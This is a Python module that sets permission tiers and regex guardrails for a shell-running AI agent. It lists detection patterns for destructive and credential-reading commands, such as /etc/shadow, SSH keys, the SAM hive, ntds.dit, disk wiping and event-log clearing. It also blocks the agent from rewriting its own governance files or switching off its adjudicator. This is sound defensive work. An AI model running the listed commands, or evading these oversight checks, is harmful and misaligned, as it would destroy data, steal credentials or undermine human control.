"""Permission tiers and safety guardrails for the agent.

Four tiers since 2026-10-13 (THE WARDEN'S FLOOR):
  green  — auto-execute without asking
  yellow — notify the user and EXECUTE, without blocking. The notice is a
           record of what happened, not a veto gate: nothing waits for a
           human answer and no one is asked to approve. (R3: yellow never
           claimed a veto it does not have.)
  red    — require explicit approval
  defcon — THE FLOOR: destructive action aimed at the OS itself, OS-user
           data, credentials, doctrine files, or disk/boot/registry
           primitives. Rendered "DEFCON 1". Approval must be deliberate
           (typed / two-step), never a reflexive click. No remote ruleset
           may ever lower a tier below this floor.

ONE LAYER OF SEVERAL, AND HONEST ABOUT IT (R4): this module is a regex and
structural TRIPWIRE — cheap, deterministic, and the first thing a command
meets. It is paired with the Security Adjudicator (harness/adjudicator.py),
a model-moderated second layer that can RAISE a tier or hold/deny a command
but may never lower one below this floor. Neither layer is a sandbox. This
one reads text and structure, so a sufficiently novel obfuscation can pass
it; that is exactly why the Adjudicator and the operator's own approval sit
behind it, and why this docstring claims no more than a tripwire can do.

Also since 2026-10-13: Windows red vocabulary (the gate was Unix-born and
classified `del /s /q C:\\Users` as yellow), wrapper unwrapping
(`powershell -Command "..."` payloads are classified on their contents;
`-EncodedCommand` is opaque by construction and floors at defcon), and a
scratch exemption (provably-safe deletions under /tmp, the OS temp dir, or
a registered scratch root are green).

Wave 2 (2026-11-22): B2 widened CONSTITUTION_FILENAMES + shell DEFCON write
floor to SCARS.md, adjudicator.json, safety.py, adjudicator.py; B5 bumped
`python -m harness.scars promote` to red; C3 normalized path/wrapper prefixes
(`/bin/rm`, `busybox`/`command`/`env`, `\\rm`), force-push flag orders, and
destructive git subcommands (`checkout --`, `stash clear|drop`, `branch -D`).

Protected suites: tests/test_safety_*.py + tests/test_wave2_safety_hardening.py.
"""

import posixpath
import re
import tempfile

# Canonical doctrine & governance files that must never be written without
# explicit human approval (consumed by file_edit._constitution_block and the
# shell DEFCON floor below).
CONSTITUTION_FILENAMES: frozenset[str] = frozenset({
    "constitution.py", "SOUL.md", "MEMORY.md", "SCARS.md",
    "adjudicator.json", "adjudicator.py", "safety.py",
})

# Case-insensitive alternation (longest-first) for shell write vectors.
_DOCTRINE_FILES = (
    r"(?i:" + "|".join(re.escape(n) for n in sorted(CONSTITUTION_FILENAMES, key=len, reverse=True)) + r")(?![\w])"
)
_DOCTRINE_PATH = r"[^\s'\"|;&<>]*"

GREEN_PATTERNS = [
    r"^ls\b",
    r"^cat\b",
    r"^head\b",
    r"^tail\b",
    r"^grep\b",
    r"^find\b",
    r"^pwd$",
    r"^echo\b",
    r"^date$",
    r"^whoami$",
    r"^git\s+(status|log|diff|branch|show|remote)",
    r"^git\s+fetch\b",
    r"^aws\s+(s3\s+ls|dynamodb\s+describe|ec2\s+describe|sts\s+get|cloudformation\s+describe|cloudformation\s+list|ce\s+get)",
    r"^pip\s+(list|show|freeze)",
    r"^sam\s+(validate|build)",
    r"^df\b",
    r"^free\b",
    r"^uptime$",
    r"^wc\b",
    r"^sort\b",
    r"^du\b",
    # Windows / PowerShell read-only equivalents (2026-10-13)
    r"(?i)^dir\b",
    r"(?i)^type\b",
    r"(?i)^(get-childitem|gci|get-content|get-item|get-process|get-service|get-location|get-date|select-string|test-path)\b",
    r"(?i)^(tasklist|systeminfo|ipconfig|hostname)\b",
]

YELLOW_PATTERNS = [
    r"^git\s+(add|commit|push|pull|merge|checkout|switch)",
    r"^sam\s+deploy",
    r"^aws\s+s3\s+(cp|mv|sync)",
    r"^aws\s+dynamodb\s+(put-item|update-item|batch-write)",
    r"^aws\s+lambda\s+update",
    r"^pip\s+install",
    r"^sudo\s+systemctl\b",
]

RED_PATTERNS = [
    r"^rm\s",
    r"^sudo\s+rm\b",
    r"^aws\s+iam\b",
    r"^aws\s+cognito",
    r"^aws\s+secretsmanager\s+(put|update|delete)",
    r"^aws\s+cloudformation\s+(create|update|delete)",
    r"^aws\s+ec2\s+(terminate|stop|run|modify)",
    r"^aws\s+s3\s+rb\b",
    r"^aws\s+dynamodb\s+(create|delete)-table",
    r"^git\s+(push\s+--force|reset\s+--hard)",
    # Wave 2 (C3): a force push is forced wherever the flag sits — `git push
    # -f`, `git push origin main -f`, `git push origin main --force`,
    # `git push --force origin main` are one act, not four tiers. Plain
    # `git push origin main` stays yellow.
    r"(?i)^git\s+(?:(?:-C|-c)\s+\S+\s+)*push\b.*(?:"
    r"(?<![-\w])--force(?:-with-lease)?(?![-\w])"
    r"|(?<!\S)-[A-Za-z]*f[A-Za-z]*(?!\S))",
    # Wave 2 (C3): destructive git SUBCOMMANDS are red even inside a trusted
    # repo. `git checkout -- <path>` / `git checkout .` throw away local work,
    # `git stash clear|drop` destroys stashes, `git branch -D` deletes a
    # branch. Red sits above _TRUSTED_GIT_ITER, so they never step down —
    # while `checkout -b`, `branch -a`, `stash push` and `stash list` do.
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*checkout\s+(?:--\s+\S|--\s*$|\.(?:/|\s|$))",
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*restore\s+(?:--\s|\.(?:/|\s|$))",
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*stash\s+(?:clear|drop)\b",
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*branch\s+(?:-D\b|-d\b|--delete\b)",
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*reset\s+--hard\b",
    # Wave 2 (B5-scars): promoting a scar rewrites the body's earned doctrine.
    # It is a doctrine change, so it needs a human — path-qualified
    # interpreters (`/usr/bin/python3`) are normalized before matching.
    r"(?i)^(?:python[\d.]*|py)\s+-m\s+harness\.scars\s+"
    r"(?:promote|demote|rewrite|clear|delete|remove|forget)\b",
    r"^shutdown\b",
    r"^reboot\b",
    # `curl ... | sh` is no longer a string here: I-034's `_tier0` reads it
    # as STAGES (any interpreter fed by a pipe is red), so prose that merely
    # MENTIONS `base64|sh` inside a quoted prompt no longer reds a wake call.
    # Destructive primitives that previously slipped classification
    r"^find\b.*\s-delete\b",
    r"^xargs\b.*\brm\b",
    r"^(sudo\s+)?shred\b",
    r"^(sudo\s+)?truncate\b",
    r"^(sudo\s+)?chmod\s+.*-R.*\s+/\s*$",
    r"^git\s+clean\b.*\s-\w*f",
    # Windows destructive vocabulary (2026-10-13) — the gate was Unix-born
    # and let `del /s /q C:\*` through as yellow. Floor hits escalate to
    # defcon before these are consulted.
    r"(?i)^(remove-item|ri)\b",
    r"(?i)^del\b",
    r"(?i)^erase\b",
    r"(?i)^(rd|rmdir)\b",
    r"(?i)^move-item\b",
    r"(?i)^clear-content\b",
    r"(?i)(^|\|)\s*(iex|invoke-expression)\b",
    r"(?i)\biex\s*\(",
    r"(?i)^schtasks\b.*/(delete|create|change)",
    r"(?i)^sc(\.exe)?\s+(delete|config|stop)\b",
    r"(?i)^taskkill\b.*/f",
    r"(?i)^(stop|restart)-computer\b",
    r"(?i)^set-executionpolicy\b",
    r"(?i)^netsh\s+advfirewall\b",
    r"(?i)^net\s+user\b",
    r"(?i)^(stop|set)-service\b",
]

# ── THE FLOOR (defcon) ───────────────────────────────────────────────────
# Standalone primitives: disk, boot, registry, shadow copies, event logs,
# opaque encoded payloads, secret reads, doctrine writes. A remote ruleset
# may map new patterns UP to defcon; nothing may map these down.

DEFCON_PATTERNS = [
    # disk / filesystem / boot
    r"(?i)^(sudo\s+)?mkfs",
    r"(?i)^(sudo\s+)?wipefs\b",
    r"(?i)^(sudo\s+)?dd\b.*\bof=/dev/",
    r"(?i)^diskpart\b",
    r"(?i)\bformat-volume\b",
    r"(?i)^format\s+[a-z]:",
    r"(?i)^bcdedit\b",
    r"(?i)\bvssadmin\b.*\bdelete\b",
    r"(?i)^reg(\.exe)?\s+(delete|add)\b",
    r"(?i)^cipher\s+/w",
    r"(?i)\bwevtutil\s+cl\b",
    # opaque encoded payloads — cannot be inspected, floor by construction
    r"(?i)\s-enc(odedcommand)?\b",
    # secret / credential reads
    r"(?i)/etc/shadow\b",
    r"(?i)/etc/sudoers\b",
    r"(?i)\.ssh[\\/]id_[a-z0-9_]+(?!\.pub)(\s|$|[\"'])",
    r"(?i)system32[\\/]+config[\\/]+sam\b",
    r"(?i)ntds\.dit",
    r"(?i)/api/keychain/reveal\b",
    r"(?i)/api/aedk\b",
    # doctrine writes (moved up from red 2026-10-13, + PowerShell verbs).
    # The filenames are CONSTITUTION_FILENAMES itself (Wave 2, B2), so the
    # governance record, the judge's config, and the gate/judge code are
    # covered by the same vectors that already covered SOUL/MEMORY/the
    # constitution: redirect, tee, sed -i, awk -i, cp, mv, install,
    # truncate, patch, rsync, inline interpreter code, PowerShell writers.
    r"(?i)\bsed\b.*-i\b.*" + _DOCTRINE_FILES,
    r"(?i)\bawk\b.*-i\b.*" + _DOCTRINE_FILES,
    r"(?i)\bcp\b.*" + _DOCTRINE_FILES,
    r"(?i)\bmv\b.*" + _DOCTRINE_FILES,
    r"(?i)\binstall\b.*" + _DOCTRINE_FILES,
    r"(?i)>\s*" + _DOCTRINE_PATH + _DOCTRINE_FILES,
    r"(?i)\btee\b.*" + _DOCTRINE_FILES,
    r"(?i)(?:python3?|ruby|node|perl)\b.*-c\b.*" + _DOCTRINE_FILES,
    r"(?i)\btruncate\b.*" + _DOCTRINE_FILES,
    r"(?i)\bpatch\b.*" + _DOCTRINE_FILES,
    r"(?i)\brsync\b.*" + _DOCTRINE_FILES,
    r"(?i)\bdd\b.*of=[^\s]*" + _DOCTRINE_FILES,
    r"(?i)\b(set-content|out-file|add-content|clear-content)\b.*"
    + _DOCTRINE_FILES,
    # the Security Adjudicator's switch (2026-11-20): only the person turns it,
    # from the Tower in their browser. A shell calling it is the mind trying to
    # change who judges it, so it stands at the floor, which delegate never clears.
    r"(?i)https?://[^\s'\"]*/api/adjudicator/mode",
    r"(?i)\b(curl|wget|invoke-webrequest|invoke-restmethod|iwr|irm|urllib|requests|httpx|http\.client)\b.*adjudicator/mode",
]

# Destructive verbs: when one of these aims at a protected path, the
# segment is a floor violation (defcon).
_DESTRUCTIVE_VERB = re.compile(
    r"(?i)^(sudo\s+)?(rm|shred|truncate|unlink|chmod|chown|mv|cp|install|"
    r"del|erase|rd|rmdir|remove-item|ri|move-item|"
    r"set-content|out-file|add-content|clear-content|"
    r"icacls|takeown|attrib|robocopy|rsync)\b")

# Mutating-in-place verbs: destructive ONLY with their in-place flag, so they
# cannot join _DESTRUCTIVE_VERB (a bare `sed s/a/b/ f` only prints). Relevance
# against a protected path floors them (Fix 3, 2026-11-02).
_MUTATING_VERB = re.compile(r"(?i)^(sudo\s+)?sed\b.*\s-i\b")

# Pure deletion verbs eligible for the scratch-green exemption.
_DELETE_VERB = re.compile(r"(?i)^(rm|del|erase|rd|rmdir|remove-item|ri)\b")
_WIN_DELETE_VERBS = {"del", "erase", "rd", "rmdir"}

# A path segment that marks a subtree as a repo's own disposable scratch. The
# whole point of I-026: deleting the body's own build litter inside a repo it
# is trusted in must not raise a card that claims infrastructure changes.
_SCRATCH_SEGMENT_NAMES = frozenset({"_scratch", "scratch", "tmp"})

# ── scratch roots ────────────────────────────────────────────────────────

_scratch_roots: list[str] = []


def _norm(p: str) -> str:
    """Normalize a path-ish string for comparison: backslashes → slashes,
    lowercase, collapsed. Purely textual — never touches the filesystem."""
    return posixpath.normpath(p.replace("\\", "/").lower())


def register_scratch_root(path) -> None:
    """Register a dedicated scratch directory whose contents may be deleted
    at green tier. The root itself never qualifies — only children."""
    n = _norm(str(path))
    if n and n != "/" and n not in _scratch_roots:
        _scratch_roots.append(n)


def _default_scratch_roots() -> list[str]:
    roots = ["/tmp", "/var/tmp"]
    try:
        t = _norm(tempfile.gettempdir())
        if t and t != "/" and t not in roots:
            roots.append(t)
    except Exception:
        pass
    return roots


def _token_is_safe_scratch(tok: str) -> bool:
    """True iff `tok` provably points INSIDE a scratch root: absolute, no
    traversal, no variables, no quotes-with-tricks. One failure → not safe."""
    t = tok.strip("\"'")
    if not t:
        return False
    for bad in ("..", "~", "$", "%", "`"):
        if bad in t:
            return False
    s = t.replace("\\", "/")
    is_abs = s.startswith("/") or re.match(r"(?i)^[a-z]:/", s)
    if not is_abs:
        return False
    n = _norm(s)
    # Windows per-user temp is always scratch.
    if re.match(r"^[a-z]:/users/[^/]+/appdata/local/temp/.+", n):
        return True
    for root in _default_scratch_roots() + list(_scratch_roots):
        if n != root and n.startswith(root + "/"):
            return True
    return False


def _token_is_repo_local_scratch(tok: str, repo: str | None) -> bool:
    """True iff `tok` provably points INSIDE a scratch subtree OF A REGISTERED
    TRUSTED REPO — e.g. <repo>/tests/_scratch/, <repo>/tmp/, <repo>/scratch/.

    Strictly textual (never touches disk), and strictly narrower than
    `_token_is_safe_scratch`: it demands a real repo binding, an absolute
    clean path with no traversal/variables, and a segment named `_scratch`,
    `scratch` or `tmp` BELOW the repo root. A delete of a repo's OWN build
    litter is not a destructive act against the operator's data — it is the
    body tidying its own workbench, which is precisely what this exemption
    grants (the operator, 2026-11-04: a `del` in a project's scratch read as
    an Azure-rewiring warning, and it was wrong).
    """
    if not repo:
        return False
    t = tok.strip("\"'")
    if not t:
        return False
    for bad in ("..", "~", "$", "%", "`"):
        if bad in t:
            return False
    s = t.replace("\\", "/")
    r = _norm(str(repo))
    if s.startswith("/") or re.match(r"(?i)^[a-z]:/", s):
        n = _norm(s)
        if not (n != r and n.startswith(r + "/")):
            return False
        inner = n[len(r) + 1:]
    else:
        # A RELATIVE path is resolved against the repo the command runs in —
        # this is the shape the operator actually typed (`del tests\_scratch\
        # edit_t.py`). No traversal and no variables were already enforced.
        inner = _norm(s).lstrip("./")
    if not inner:
        return False
    for seg in inner.split("/"):
        if seg in _SCRATCH_SEGMENT_NAMES:
            return True
    return False


def _is_scratch_delete(cmd: str, working_dir: str | None = None) -> bool:
    """True iff the command is a pure deletion whose every path argument is
    provably inside a scratch root — a default temp root, a registered scratch
    root, or (new, I-026) a scratch subtree of the trusted repo the command
    runs in. Conservative: any doubt → False."""
    cmd = _strip_discarding_redirects(cmd)
    m = _DELETE_VERB.match(cmd)
    if not m:
        return False
    verb = m.group(1).lower()
    rest = cmd[m.end():].strip()
    if not rest:
        return False
    paths = []
    for tok in re.split(r"[\s,]+", rest):  # `Remove-Item a,b`, `del a,b`, PowerShell `rm a,b`: each path
        if not tok or tok.startswith("-"):
            continue  # unix/PowerShell flag
        if verb in _WIN_DELETE_VERBS and re.match(r"(?i)^/[a-z]{1,2}$", tok):
            continue  # cmd.exe flag (/s /q /f)
        paths.append(tok)
    if not paths:
        return False
    if all(_token_is_safe_scratch(p) for p in paths):
        return True
    # The repo-local scratch rule (I-026): only ever consulted when the command
    # runs INSIDE a registered trusted repo. A bare delete with no working_dir,
    # or one whose paths leave the repo, stays exactly as it was.
    repo = _trusted_repo_containing(working_dir)
    if repo and all(_token_is_repo_local_scratch(p, repo) for p in paths):
        return True
    return False


# ── Trusted Workspace Roots (THE /repo ORGAN, Slice 1) ───────────────────
# A "trusted repo" is a working tree the operator has explicitly bound to
# this body. Inside it, local git *iteration* (add/commit/checkout/switch/
# branch/merge/stash/pull) steps down from yellow to green — the body may
# loop on its own work without asking every turn. Nothing above the floor
# steps down: `git push` stays yellow, `git push --force` / `git reset
# --hard` / `git clean -f` / arbitrary `rm` stay red, and DEFCON patterns
# and protected floor paths never move.

_trusted_repos: list[str] = []

# Local git iteration patterns that may step down to green inside a trusted
# repo. Deliberately excludes `push` (the write leaves the machine). Git's own
# global `-C <dir>` / `-c key=value` words are allowed in front, since
# `git -C <repo> add .` is the same iteration as `git add .` (Wave 2, C3).
_TRUSTED_GIT_ITER = re.compile(
    r"^git\s+(?:(?:-C|-c)\s+\S+\s+)*"
    r"(add|commit|pull|merge|checkout|switch|branch|stash)\b")


def is_unsafe_repo_root(path) -> bool:
    """True for a path that must NEVER become a trusted repo root: the
    filesystem root, a bare drive root, a protected floor path, a home root
    (``/home/<user>``, ``/Users/<user>``, ``C:\\Users\\<user>``), ``~/.ssh``
    or the mind's own data root. Purely textual — never touches disk."""
    if path is None:
        return True
    s = str(path).strip()
    if not s:
        return True
    n = _norm(s)
    if n in ("/", "."):
        return True
    if re.match(r"(?i)^[a-z]:/?\*?$", n):
        return True  # a bare drive root (C:\ or C:\*)
    if re.match(r"(?i)^/(home|users)/[^/]+/?$", n):
        return True  # unix/mac home root
    if re.match(r"(?i)^[a-z]:/users/[^/]+/?$", n):
        return True  # windows home root
    if re.search(r"(?i)(^|/)\.ssh/?$", n):
        return True
    if re.search(r"(?i)(^|/)\.local/share/aedelgard/?$", n):
        return True
    if _segment_hits_protected(s):
        return True
    return False


def register_trusted_repo(path) -> None:
    """Register a working tree as a trusted repo. Refuses any protected or
    unsafe root (THE FLOOR outranks convenience)."""
    if is_unsafe_repo_root(path) is True:
        raise ValueError("Refused: path is a protected or unsafe root")
    n = _norm(str(path))
    if n and n not in _trusted_repos:
        _trusted_repos.append(n)


def unregister_trusted_repo(path) -> None:
    """Forget a trusted repo root. Unknown paths are a no-op."""
    n = _norm(str(path))
    while n in _trusted_repos:
        _trusted_repos.remove(n)


def clear_trusted_repos() -> None:
    """Forget every trusted repo root (tests, teardown, a fresh process)."""
    _trusted_repos.clear()


def is_in_trusted_repo(working_dir) -> bool:
    """True when ``working_dir`` is equal to, or a subdirectory of, a
    registered trusted repo — and is not itself a protected floor path."""
    if not working_dir:
        return False
    n = _norm(str(working_dir))
    if not n or is_unsafe_repo_root(n):
        return False
    for root in _trusted_repos:
        if n == root or n.startswith(root + "/"):
            return True
    return False


def _trusted_repo_containing(working_dir) -> str | None:
    """The registered trusted repo root that contains ``working_dir``, or None.
    Mirrors :func:`is_in_trusted_repo` but RETURNS the root, so the repo-local
    scratch rule can prove a path sits under a repo that was actually bound."""
    if not working_dir:
        return None
    n = _norm(str(working_dir))
    if not n or is_unsafe_repo_root(n):
        return None
    best = None
    for root in _trusted_repos:
        if n == root or n.startswith(root + "/"):
            if best is None or len(root) > len(best):
                best = root
    return best


# ── protected paths (the floor's territory) ──────────────────────────────

_PROTECTED_SEGMENT_RES = [
    # Windows OS trees (with or without a drive letter prefix)
    re.compile(r"(?i)(^|[\s\"'=])([a-z]:)?[\\/](windows|program files( \(x86\))?|programdata|recovery)([\\/]|\b)"),
    re.compile(r"(?i)[\\/](system32|syswow64)([\\/]|\b)"),
    # Windows user profiles. A blanket C:\\Users rule floored developer
    # workspaces under the profile (C:\\Users\\alice\\git\\...) too, so the
    # floor is drawn around the parts that are actually personal data:
    #   (a) bare C:\\Users / C:\\Users\\ — the user tree root itself.
    #   (b) a bare profile root C:\\Users\\<user> (with or without a trailing
    #       separator) — the home directory itself.
    #   (c) the personal shell folders inside a profile.
    #   (d) the mind's own Windows data root AppData\\(Local|Roaming)\\Aedelgard,
    #       EXCEPT its operational queues (scratch/drone/inbox/debug/mind/
    #       webview2), which the bell and drone service own.
    # Per-user temp stays scratch (handled before the floor).
    re.compile(r"(?i)(^|[\s\"'=])([a-z]:)[\\/]users/?(?=$|[\s\"'])"),
    re.compile(r"(?i)(^|[\s\"'=])([a-z]:)[\\/]users[\\/][^/\s\"'\\]+[\\/]?$"),
    re.compile(r"(?i)[\\/]users[\\/][^/\s\"'\\]+[\\/](documents|desktop|downloads|pictures|music|videos|onedrive|favorites|links|contacts|saved games)([\\/]|$)"),
    re.compile(r"(?i)[\\/]appdata[\\/](local|roaming)[\\/]aedelgard(?![\\/](scratch|drone|inbox|debug|mind|webview2)([\\/]|$))([\\/]|\b)"),
    # Unix system trees
    re.compile(r"(?i)(^|[\s\"'=])/(etc|boot|usr|bin|sbin|lib|lib64|root|dev|proc|sys|srv)(/|\b)"),
    re.compile(r"(?i)(^|[\s\"'=])/var(?!/tmp)(/|\b)"),
    # Home directory roots (the directory itself) — unix and mac
    re.compile(r"(?i)(^|[\s\"'])/(home|users)/[^/\s\"']+/?(?=$|[\s\"'])"),
    # Credential dirs anywhere under a home
    re.compile(r"(?i)[\\/]\.(ssh|aws|gnupg|kube|password-store)([\\/]|\b)"),
    re.compile(r"(?i)(^|[\s\"'])~[\\/]\.(ssh|aws|gnupg|kube|password-store)([\\/]|\b)"),
    # The mind's own data root — crown jewels are the floor, but its
    # operational queues (scratch/drone/inbox/debug/mind/webview2) are not.
    re.compile(r"(?i)[\\/]\.local/share/aedelgard(?!/scratch|/drone|/inbox|/debug|/mind|/webview2)(/|\b)"),
    # Bare ~ or $HOME as a destructive target
    re.compile(r"(^|\s)~/?(\s|$)"),
    re.compile(r"(^|\s)\$HOME\b"),
]


def _segment_hits_protected(seg: str) -> bool:
    s = seg.replace("\\", "/")
    for rx in _PROTECTED_SEGMENT_RES:
        if rx.search(s):
            return True
    # Token-level re-check with traversal normalized: /tmp/../etc/x → /etc/x
    for tok in s.split():
        t = tok.strip("\"'")
        if t in ("/", "/*"):
            return True
        if re.match(r"(?i)^[a-z]:[/\\]?\*?$", t):
            return True  # a bare drive root (C:\ or C:\*) is the floor
        if t.startswith("/") and ".." in t:
            n = posixpath.normpath(t)
            for rx in _PROTECTED_SEGMENT_RES:
                if rx.search(" " + n):
                    return True
    return False


# ── doctrine targets (a write to the mind's own law) ──────────────────────
# The floor above catches doctrine writes through the well-known VECTORS. These
# helpers catch them through the TARGET, so a vector nobody thought of still
# meets the floor when what it writes is the constitution, the scars, the
# judge's config, or the gate itself.

_DOCTRINE_NAMES_LC = frozenset(n.lower() for n in CONSTITUTION_FILENAMES)

# Verbs that WRITE their last path argument (or an in-place edit). `rm` is
# deliberately absent: deleting a doctrine file is already red, and the
# operator's own remediation (`rm -f config/adjudicator.json`) must stay in
# the red tier its Ring-0 guard depends on.
_DOCTRINE_WRITE_VERB = re.compile(
    r"(?i)^(?:sudo\s+(?:-\S+\s+)*)?(?:cp|mv|install|rsync|tee|truncate|patch|"
    r"sed|awk|set-content|out-file|add-content|clear-content|"
    r"python[\d.]*|ruby|node|perl)\b")


def _mentions_doctrine(text: str) -> bool:
    """True iff `text` names any doctrine file (case-insensitive, any path
    spelling). Purely textual — never touches the filesystem."""
    try:
        return bool(re.search(_DOCTRINE_FILES, text))
    except Exception:
        return False


def _is_doctrine_target(tok: str) -> bool:
    """True iff a WRITE TARGET's final path component is a doctrine filename:
    absolute, relative, `..`-traversing, Windows-backslashed, or a case
    variant are all the same file. Purely textual."""
    t = tok.strip().strip("\"'").rstrip("/\\")
    if not t:
        return False
    t = t.replace("\\", "/")
    return t.rsplit("/", 1)[-1].lower() in _DOCTRINE_NAMES_LC


# ── wrapper unwrapping ───────────────────────────────────────────────────

_PS_WRAPPER = re.compile(r"(?i)^(powershell|pwsh)(\.exe)?\s+")
_PS_PAYLOAD = re.compile(r"(?i)[-/]c(ommand)?\s+(.+)$")
_CMD_WRAPPER = re.compile(r"(?i)^cmd(\.exe)?\s+/c\s+(.+)$")


def _strip_payload_quotes(p: str) -> str:
    p = p.strip()
    if len(p) >= 2 and p[0] == p[-1] and p[0] in ("'", '"'):
        p = p[1:-1]
    p = p.strip()
    if p.startswith("{") and p.endswith("}"):
        p = p[1:-1].strip()
    return p


def _wrapper_payload(cmd: str) -> str | None:
    """Extract the inner command from `powershell -Command "..."` or
    `cmd /c "..."`. Returns None when the command is not a wrapper.

    The wrapper is recognized after prefix normalization, so a path-qualified
    `powershell.exe` is unwrapped exactly like the bare verb (C3)."""
    cmd = _unwrap_prefixes(cmd)
    if _PS_WRAPPER.match(cmd):
        m = _PS_PAYLOAD.search(cmd)
        if m:
            return _strip_payload_quotes(m.group(2))
        return None
    m = _CMD_WRAPPER.match(cmd)
    if m:
        return _strip_payload_quotes(m.group(2))
    return None


# ── C3 (Wave 2): the same act in a different spelling ─────────────────────
# `/bin/rm`, `/usr/bin/rm`, `busybox rm`, `command rm`, `env rm`, `env FOO=1
# rm`, `\rm` are ONE command. The red/defcon tables are anchored on the bare
# verb, so before this cut every decoration hid the verb from the gate
# (`/bin/rm -rf /etc` scored yellow while `rm -rf /etc` floored).
#
# Normalization is STRICTLY RAISING in intent: it is used to prove a floor,
# red or scratch-exemption, and to recognize trusted-repo git iteration. It
# never manufactures a lower tier out of a higher one, because the only text
# it removes is the leading wrapper/decoration — never a path, never an
# argument, and never a verb.
_WRAPPER_WORDS = frozenset({"busybox", "command", "env", "nohup"})


def _bare_binary(tok: str) -> str:
    """The verb a token names, stripped of shell escape and path decoration:
    ``/bin/rm`` → ``rm``, ``\\rm`` → ``rm``, ``C:\\bin\\del.exe`` → ``del``.
    Purely textual; returns "" for an empty token."""
    t = tok.strip()
    if not t:
        return ""
    t = t.strip("\"'")
    # A shell escape of the first character: `\rm` is just `rm`. A real
    # Windows path has more than one backslash, so it is not an escape.
    if t.startswith("\\") and "\\" not in t[1:] and "/" not in t:
        t = t[1:]
    t = t.replace("\\", "/")
    if "/" in t:
        t = t.rsplit("/", 1)[-1]
    if t.lower().endswith(".exe"):
        t = t[:-4]
    return t


def _unwrap_prefixes(cmd: str) -> str:
    """`cmd` with path-qualified/escaped binaries, `busybox` / `command` /
    `env` wrappers (and their own flags / `VAR=value` words) removed from the
    FRONT, so every anchored pattern sees the verb the shell will run.
    Bounded, never raises; on any oddity it returns what it has."""
    try:
        s = cmd.lstrip()
        for _ in range(8):
            parts = s.split(None, 1)
            if not parts:
                return s
            head = parts[0]
            rest = parts[1] if len(parts) > 1 else ""
            bare = _bare_binary(head)
            if bare and bare != head:
                s = (bare.lower() + (" " + rest if rest else "")).strip()
                continue
            if bare.lower() in _WRAPPER_WORDS and rest:
                s = rest.lstrip()
                # The wrapper's own flags and assignments are not the verb.
                while True:
                    more = s.split(None, 1)
                    if not more:
                        break
                    nxt = more[0]
                    if nxt.startswith("-") or re.match(r"(?i)^[a-z_]\w*=", nxt):
                        s = more[1].lstrip() if len(more) > 1 else ""
                        continue
                    break
                continue
            return s
        return s
    except Exception:
        return cmd


# ── classification ───────────────────────────────────────────────────────

# Shell control operators that chain commands: ; && || | & and newlines.
_CONTROL_SPLIT = re.compile(r"[;|&\n]+")

# DISCARDS STRIPPED BEFORE CLASSIFICATION (2026-11-02). A redirect that
# provably THROWS OUTPUT AWAY (`>/dev/null`, `&>/dev/null`, `2>&1`) is not a
# path and not a write, but it read as both: it poisoned
# `_is_scratch_delete`'s per-token scan (so `rm -rf /tmp/x 2>/dev/null` fell
# to the `^rm\s` RED pattern) and its `&` tripped `_CONTROL_SPLIT`, leaving a
# segment `rm -rf /tmp/x 2>` that ALSO matched red. Two approval cards in
# twenty minutes on 2026-11-02 came from this and nothing else.
#
# THE GUARD RAIL: only redirects with the literal target `/dev/null` (or a
# descriptor duplication `2>&1` / `>&2`) are removed. A redirect to any real
# target is a WRITE and is deliberately left in place, so it keeps poisoning
# the set — `rm -rf /tmp/x > /etc/passwd` must stay defcon, not become green.
# Stripping is bounded by a token boundary on both sides, so a redirect glued
# into a word (`echo a2>/dev/null`) is left untouched rather than mis-read.
_DISCARD_REDIRECT = re.compile(
    r"(?:^|(?<=[\s;|&]))(?:\d?&?>>?|&>>?)\s*/dev/null(?=$|[\s;|&])"
    r"|(?:^|(?<=[\s;|&]))\d?>&\d(?=$|[\s;|&])"
)


def _strip_discarding_redirects(cmd: str) -> str:
    """Remove redirects that provably discard output. Never raises.

    Removes only `/dev/null` targets and fd duplications; every other
    redirect survives and keeps its severity. Idempotent."""
    try:
        return _DISCARD_REDIRECT.sub(" ", cmd)
    except Exception:
        return cmd


# ── EXECUTOR PAYLOADS (2026-11-02, Fix 2 half A) ─────────────────────────
# `sh -c "rm -rf /etc"` was YELLOW while the equivalent
# `powershell -Command "Remove-Item -Recurse ..."` was defcon — the same
# danger scored differently by which shell's wrapper it wore. The payload of
# a shell/inline-code invocation is OP, not data, and is scored by its body
# (recursively). Wrappers `powershell` / `cmd /c` are handled above by
# `_wrapper_payload`; this is their missing unix/inline-code sibling.
#
# Bounded by depth in the caller. The body is scored as OP, so an unreadable
# body (`python -c`, `perl -e`) keeps at least a floor — never a verdict.
_EXECUTOR = re.compile(
    r"(?i)^(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+(?:\S+=\S*\s+)*)?"
    r"(?P<exe>eval|exec|sh|bash|zsh|dash|ksh|ash|python3?|perl|ruby|node|php)"
    r"(?:\.exe)?\s*(?P<flag>-c|-e)?\s*"
    r"(?:(?P<q>['\"])(?P<body>.*)(?P=q)|(?P<bare>\S.*))?\s*$",
    re.DOTALL,
)


def _executor_payload(cmd: str) -> str | None:
    """The OP body of a shell/inline-code invocation, or None. Never raises.

    Recognized after prefix normalization (C3), so `/bin/sh -c "..."`,
    `busybox sh -c "..."` and `env FOO=1 sh -c "..."` give up their body the
    same way the bare verb does."""
    try:
        m = _EXECUTOR.match(_unwrap_prefixes(cmd.strip()))
        if not m:
            return None
        body = m.group("body")
        if body is None:
            body = m.group("bare")
        return body
    except Exception:
        return None


def _split_unquoted(cmd: str) -> list[str]:
    """Split on ; | & and newlines that are NOT inside a quote (half B).

    The old `_CONTROL_SPLIT` split quoted DATA, so `grep -n 'a; rm -rf /etc'`
    scored defcon on its own search term, and a `;` inside a heredoc could not
    be studied without tripping the gate. Quotes are now structure, not noise.
    A backslash escapes the next char inside a quote. Never raises; on any
    oddity the caller still holds the unsplit whole-string verdict."""
    out, buf, quote = [], [], None
    i = 0
    n = len(cmd)
    while i < n:
        ch = cmd[i]
        if quote:
            if ch == "\\" and i + 1 < n:
                buf.append(ch)
                buf.append(cmd[i + 1])
                i += 2
                continue
            if ch == quote:
                quote = None
            buf.append(ch)
        else:
            if ch in "'\"":
                quote = ch
                buf.append(ch)
            elif ch in ";|&\n":
                out.append("".join(buf))
                buf = []
            else:
                buf.append(ch)
        i += 1
    out.append("".join(buf))
    return [seg for seg in out if seg.strip()]

